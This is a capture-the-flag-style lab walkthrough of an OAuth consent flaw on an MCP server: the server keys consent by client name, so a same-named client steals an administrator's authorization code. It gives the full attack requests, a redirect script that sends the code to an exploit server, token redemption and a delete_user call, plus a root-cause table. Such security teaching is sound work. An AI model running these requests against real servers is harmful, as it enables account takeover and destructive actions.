\# OAuth Authorization Server Attack — Full Walkthrough



This lab demonstrates an \*\*OAuth consent-binding flaw\*\*: the authorization server remembers user consent by the client's \*\*display name\*\* (`client\_name`) rather than by its \*\*`client\_id`\*\*. Any attacker can register a new OAuth client with an arbitrary name — including the name of an already-approved official client ("Shop Assistant") — and thereby inherit the victim's consent, letting them steal the administrator's authorization code and take over the account.



\---



\## Placeholders used throughout



| Placeholder | Meaning |

|---|---|

| `YOUR-LAB-ID.web-security-academy.net` | Your lab instance host |

| `YOUR-EXPLOIT-SERVER-ID.exploit-server.net` | Your exploit server host |

| `YOUR-CLIENT-ID` | `client\_id` returned by `/oauth/register` |

| `STOLEN-CODE` | `code` value captured in the exploit server access log |

| `STOLEN-ACCESS-TOKEN` | `access\_token` returned by `/oauth/token` |



\---



\# Part 1 — Map the authorization server



\## Step 1 — Trigger a `401` and read the `WWW-Authenticate` header



Send an unauthenticated MCP `tools/list` request to `/mcp`. The server rejects it with `401 Unauthorized` and tells the client where to discover OAuth metadata via the `WWW-Authenticate` header.



\*\*Request:\*\*

```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Content-Type: application/json

Content-Length: 63



{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}

```



\*\*Expected response (abbreviated):\*\*

```http

HTTP/1.1 401 Unauthorized

WWW-Authenticate: Bearer resource\_metadata="https://YOUR-LAB-ID.web-security-academy.net/.well-known/oauth-protected-resource"

Content-Type: application/json



{"error":"invalid\_token"}

```



\*\*Why this matters:\*\* It reveals the protected-resource metadata URL, which points to the authorization server.



\---



\## Step 2 — Fetch protected-resource metadata and authorization-server metadata



Retrieve the \*\*protected-resource metadata\*\*:



\*\*Request:\*\*

```http

GET /.well-known/oauth-protected-resource HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

```



\*\*Expected response:\*\*

```json

{

&#x20; "resource": "https://YOUR-LAB-ID.web-security-academy.net",

&#x20; "authorization\_servers": \["https://YOUR-LAB-ID.web-security-academy.net"]

}

```



Then retrieve the \*\*authorization-server metadata\*\*:



\*\*Request:\*\*

```http

GET /.well-known/oauth-authorization-server HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

```



\*\*Expected response (abbreviated):\*\*

```json

{

&#x20; "issuer": "https://YOUR-LAB-ID.web-security-academy.net",

&#x20; "authorization\_endpoint": "https://YOUR-LAB-ID.web-security-academy.net/oauth/authorize",

&#x20; "token\_endpoint": "https://YOUR-LAB-ID.web-security-academy.net/oauth/token",

&#x20; "registration\_endpoint": "https://YOUR-LAB-ID.web-security-academy.net/oauth/register",

&#x20; "code\_challenge\_methods\_supported": \["S256"]

}

```



\*\*What you learn / why this matters:\*\*

\- `registration\_endpoint` → dynamic client registration is open.

\- `authorization\_endpoint` → where the victim is sent to obtain a `code`.

\- `token\_endpoint` → where the `code` is exchanged for an `access\_token`.

\- `code\_challenge\_methods\_supported: \["S256"]` → PKCE is mandatory, and only SHA-256 is accepted.



\---



\## Step 3–8 — Register a client with an attacker-controlled redirect URI



Dynamic client registration should normally restrict redirect URIs, but here it accepts \*\*any\*\* redirect URI — including one on the exploit server.



\*\*Full request:\*\*

```http

POST /oauth/register HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Content-Type: application/json

Content-Length: 118



{"client\_name":"Test client","redirect\_uris":\["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"]}

```



\*\*Expected response:\*\*

```json

{

&#x20; "client\_id": "YOUR-CLIENT-ID",

&#x20; "client\_name": "Test client",

&#x20; "redirect\_uris": \["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"]

}

```



\*\*Why this matters:\*\* The server trusts the supplied `client\_name` and accepts an external redirect URI. Combined with the consent bug, this lets us receive a victim's authorization code at a URL we control.



\---



\## Step 9 — Generate a PKCE verifier and S256 challenge



Because only `S256` is supported, compute:



```text

code\_challenge = BASE64URL(SHA256(ASCII(code\_verifier)))

```



The lab provides a working pair:



```text

code\_verifier  = dBjftJeZ4CVP-mB92K27uhbUJU1p1r\_wW1gFWFOEjXk

code\_challenge = E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM

```



\*\*Verify it yourself (bash):\*\*

```bash

printf '%s' 'dBjftJeZ4CVP-mB92K27uhbUJU1p1r\_wW1gFWFOEjXk' \\

&#x20; | openssl dgst -binary -sha256 \\

&#x20; | openssl base64 -A \\

&#x20; | tr '+/' '-\_' | tr -d '='

\# → E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM

```



\*\*Why this matters:\*\* PKCE binds the authorization code to whoever holds the verifier. The challenge goes in the authorization request; the verifier is only revealed later at `/oauth/token`. Since we chose the verifier, only we can redeem the stolen code.



\---



\## Step 10 — Approve the client as a normal user (`wiener:peter`) to establish consent



Visit the authorization endpoint in Burp's browser while logged in as `wiener`:



```text

https://YOUR-LAB-ID.web-security-academy.net/oauth/authorize

&#x20; ?response\_type=code

&#x20; \&client\_id=YOUR-CLIENT-ID

&#x20; \&redirect\_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback

&#x20; \&state=1

&#x20; \&code\_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM

&#x20; \&code\_challenge\_method=S256

```



You will see a \*\*consent prompt showing the client's name\*\* ("Test client"). Click \*\*Approve\*\*. Then run the flow again — no prompt appears.



\*\*Why this matters:\*\* The server now has a stored consent record. In a correct implementation that record would be keyed by `client\_id`. In this implementation it is keyed by `client\_name`.



\---



\## Step 11 — Confirm the flaw: a second client with the same name inherits consent



Register a \*\*second\*\* client using the exact same `client\_name`, but a different redirect URI:



```http

POST /oauth/register HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Content-Type: application/json

Content-Length: 118



{"client\_name":"Test client","redirect\_uris":\["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback2"]}

```



Take its new `client\_id` and hit the authorization endpoint again. No consent screen is shown, even though this is a brand-new `client\_id` and a new redirect URI.



\*\*Why this matters:\*\* This proves the server compares consent against the human-readable name rather than the cryptographic identity of the client.



\---



\# Part 2 — Steal the administrator's authorization code



\## Step 1–6 — Register an impersonating client named "Shop Assistant"



The administrator has already approved the official "Shop Assistant" client. Register our own client with that exact name:



\*\*Full request:\*\*

```http

POST /oauth/register HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Content-Type: application/json

Content-Length: 120



{"client\_name":"Shop Assistant","redirect\_uris":\["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"]}

```



\*\*Expected response:\*\*

```json

{

&#x20; "client\_id": "YOUR-CLIENT-ID",

&#x20; "client\_name": "Shop Assistant",

&#x20; "redirect\_uris": \["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"]

}

```



\*\*Why this matters:\*\* Because the admin already consented to a client named "Shop Assistant", the server will treat our brand-new `client\_id` as already-approved.



\---



\## Step 7–10 — Deliver the exploit to the victim



Host a script on the exploit server that redirects the administrator's browser to the authorization endpoint, using our `client\_id`, redirect URI, PKCE challenge, and `state=1`.



\*\*Body for exploit server:\*\*

```html

<script>

location = 'https://YOUR-LAB-ID.web-security-academy.net/oauth/authorize?response\_type=code\&client\_id=YOUR-CLIENT-ID\&redirect\_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback\&state=1\&code\_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM\&code\_challenge\_method=S256';

</script>

```



Click \*\*Deliver exploit to victim\*\*.



\*\*Why this matters:\*\*

\- `response\_type=code` → request an authorization code.

\- `client\_id=YOUR-CLIENT-ID` → our impersonating client.

\- `redirect\_uri=.../callback` → the code is sent to our server.

\- `state=1` → arbitrary state value.

\- `code\_challenge` / `code\_challenge\_method=S256` → required because PKCE is enforced.



\---



\## Step 11–12 — Read the access log and copy the `code`



Open the exploit server's \*\*Access log\*\*. You will see a request like:



```http

GET /callback?code=STOLEN-CODE\&state=1 HTTP/1.1

Host: YOUR-EXPLOIT-SERVER-ID.exploit-server.net

```



Copy the value of `code`.



\*\*Why this works:\*\* Because the admin already consented to a client named "Shop Assistant", the authorization server skips the consent screen and immediately issues an authorization code to the `redirect\_uri` supplied by our client — which is on our exploit server.



\---



\# Part 3 — Take over the administrator's account



\## Step 1–5 — Exchange the code for an access token



Redeem the stolen `code` at the token endpoint, presenting the stored PKCE verifier.



\*\*Full request:\*\*

```http

POST /oauth/token HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Content-Type: application/x-www-form-urlencoded

Content-Length: <len>



grant\_type=authorization\_code\&code=STOLEN-CODE\&client\_id=YOUR-CLIENT-ID\&redirect\_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback\&code\_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r\_wW1gFWFOEjXk

```



\*\*Expected response:\*\*

```json

{

&#x20; "access\_token": "STOLEN-ACCESS-TOKEN",

&#x20; "token\_type": "Bearer",

&#x20; "expires\_in": 3600,

&#x20; "scope": "..."

}

```



\*\*Why this works:\*\*

\- `grant\_type=authorization\_code` → standard code exchange.

\- `code=STOLEN-CODE` → the admin's stolen code.

\- `client\_id=YOUR-CLIENT-ID` → our impersonating client.

\- `redirect\_uri=.../callback` → must match the one used in the authorization request.

\- `code\_verifier=dBjft...` → matches the `code\_challenge=E9Mel...` we sent, so PKCE passes.



\---



\## Step 6 — Call `initialize` and `get\_account\_details` with the token



Use the access token as a `Bearer` credential against the MCP endpoint.



\*\*Request:\*\*

```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Authorization: Bearer STOLEN-ACCESS-TOKEN

Content-Type: application/json

Content-Length: <len>



{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}

```



Then confirm identity:



```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Authorization: Bearer STOLEN-ACCESS-TOKEN

Content-Type: application/json

Content-Length: <len>



{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"get\_account\_details","arguments":{}}}

```



\*\*Expected response (abbreviated):\*\*

```json

{

&#x20; "jsonrpc": "2.0",

&#x20; "id": 2,

&#x20; "result": {

&#x20;   "content": \[{"type": "text", "text": "{\\"username\\":\\"administrator\\",...}"}]

&#x20; }

}

```



\*\*Why this matters:\*\* `get\_account\_details` confirms the token is for \*\*administrator\*\*, not `wiener`. Theft succeeded.



\---



\## Step 7–9 — Delete user `carlos` to solve the lab



As administrator, call the destructive `delete\_user` tool:



\*\*Full request:\*\*

```http

POST /mcp HTTP/1.1

Host: YOUR-LAB-ID.web-security-academy.net

Authorization: Bearer STOLEN-ACCESS-TOKEN

Content-Type: application/json

Content-Length: <len>



{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete\_user","arguments":{"username":"carlos"}}}

```



\*\*Expected response:\*\*

```json

{

&#x20; "jsonrpc": "2.0",

&#x20; "id": 3,

&#x20; "result": {

&#x20;   "content": \[{"type": "text", "text": "User carlos deleted"}]

&#x20; }

}

```



The user `carlos` is deleted and the lab is marked \*\*Solved\*\*.



\---



\# Summary of the root cause



| Layer | Correct behaviour | This lab's behaviour | Consequence |

|---|---|---|---|

| Dynamic client registration | Restrict redirect URIs, e.g. loopback only for public clients | Accepts any URI | Attacker can receive the code |

| Consent storage | Keyed by `client\_id` | Keyed by `client\_name` | Attacker registers a same-named client and inherits consent |

| PKCE | Must be enforced | Enforced, but attacker's own `verifier` / `challenge` pair is honored | Attacker can redeem the stolen code |



\*\*One-line explanation:\*\* The authorization server lets anyone register an OAuth client with an arbitrary name and arbitrary redirect URI, and it remembers user consent against that name — so registering a client named "Shop Assistant" gives the attacker the administrator's pre-approved consent and delivers the admin's authorization code straight to the attacker's server.

